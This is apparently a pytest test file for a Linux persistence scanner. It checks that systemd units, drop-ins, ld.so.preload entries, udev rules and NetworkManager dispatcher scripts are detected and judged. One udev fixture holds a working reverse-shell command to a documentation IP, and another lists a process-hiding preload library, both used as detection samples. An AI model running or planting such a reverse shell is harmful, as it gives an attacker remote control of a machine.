"""Repaso del 23 de diciembre: sitios de Linux que no se miraban."""

import sys

import pytest

from bootscout import scan_linux
from bootscout.entry import CHECK
from bootscout.judge import judge


def test_path_and_socket_units_count():
    text = "a.path enabled enabled\nb.socket enabled enabled\nc.target enabled enabled\nd.service enabled enabled\n"
    assert [e.name for e in scan_linux.systemd_entries("sistema", text, text)] == ["a.path", "b.socket", "d.service"]


def test_a_path_unit_shows_the_service_it_starts(monkeypatch):
    def run(args, timeout=10):
        if "x.service" in args:
            return "ExecStart={ path=/opt/x ; argv[]=/opt/x --go ; ignore_errors=no }\n"
        return "Description=X\nTriggers=x.service\nFragmentPath=/etc/systemd/system/x.path\n"

    monkeypatch.setattr(scan_linux, "_run", run)
    entries = scan_linux.systemd_entries("sistema", "", "x.path enabled enabled\n")
    scan_linux.describe_units(entries, user=False)
    assert entries[0].command == "/opt/x --go"


def test_dropin_by_hand_is_told_but_a_packaged_one_is_not(monkeypatch):
    answer = "Description=Apt\nDropInPaths=/usr/lib/systemd/system/a.d/10.conf /etc/systemd/system/a.d/mio.conf\n"
    monkeypatch.setattr(scan_linux, "_run", lambda args, timeout=10: answer)
    [entry] = scan_linux.systemd_entries("sistema", "", "a.service enabled enabled\n")
    scan_linux.describe_units([entry], user=False)
    assert entry.extra["dropins"] == ["/etc/systemd/system/a.d/mio.conf"]
    assert any("mio.conf" in reason for reason in judge(entry).reasons)


def test_ld_so_preload_is_always_worth_a_look():
    entries = scan_linux.preload_entries("# nada\n/lib/libprocesshider.so /usr/lib/otra.so\n")
    assert [e.name for e in entries] == ["libprocesshider.so", "otra.so"]
    entries[0].exists = True
    entries[0].package = "algo"
    assert judge(entries[0]).verdict == CHECK


RULES = """# RUN+="/bin/comentario"
ACTION=="add", SUBSYSTEM=="usb", RUN+="/usr/local/bin/copia.sh %k"
ACTION=="add", SUBSYSTEM=="net", \\
  RUN{program}+="/usr/local/bin/red --up"
KERNEL=="sd*", RUN{builtin}+="kmod load loop"
ACTION=="remove", RUN+="/usr/local/bin/copia.sh fuera"
"""


def test_udev_rules_that_run_something():
    entries = scan_linux.udev_entries({"/etc/udev/rules.d/99-x.rules": RULES})
    assert [e.path for e in entries] == ["/usr/local/bin/copia.sh", "/usr/local/bin/red"]
    assert len({e.id for e in entries}) == 2


def test_udev_reverse_shell_is_flagged():
    text = 'ACTION=="add", RUN+="/bin/sh -c \'bash -i >& /dev/tcp/203.0.113.9/443 0>&1\'"\n'
    [entry] = scan_linux.udev_entries({"/etc/udev/rules.d/1.rules": text})
    assert judge(entry).verdict == CHECK


def test_a_basic_tool_does_not_vouch_for_the_rule():
    # chmod es del sistema, pero la regla que lo llama la ha escrito alguien a mano
    [entry] = scan_linux.udev_entries({"/etc/udev/rules.d/9.rules": 'RUN+="/usr/bin/chmod 666 /dev/x"'})
    assert scan_linux.owner_candidates(entry) == [("/etc/udev/rules.d/9.rules", "definición")]


@pytest.mark.skipif(sys.platform == "win32", reason="Windows no tiene permiso de ejecución")
def test_networkmanager_scripts(tmp_path):
    (tmp_path / "pre-up.d").mkdir()
    for name, mode in (("10-cosa", 0o755), ("leeme", 0o644), ("pre-up.d/20-otra", 0o755)):
        (tmp_path / name).write_text("#!/bin/sh\n")
        (tmp_path / name).chmod(mode)
    assert [e.name for e in scan_linux.dispatcher_entries(tmp_path)] == ["10-cosa", "20-otra"]
    assert scan_linux.dispatcher_entries(tmp_path / "no-existe") == []
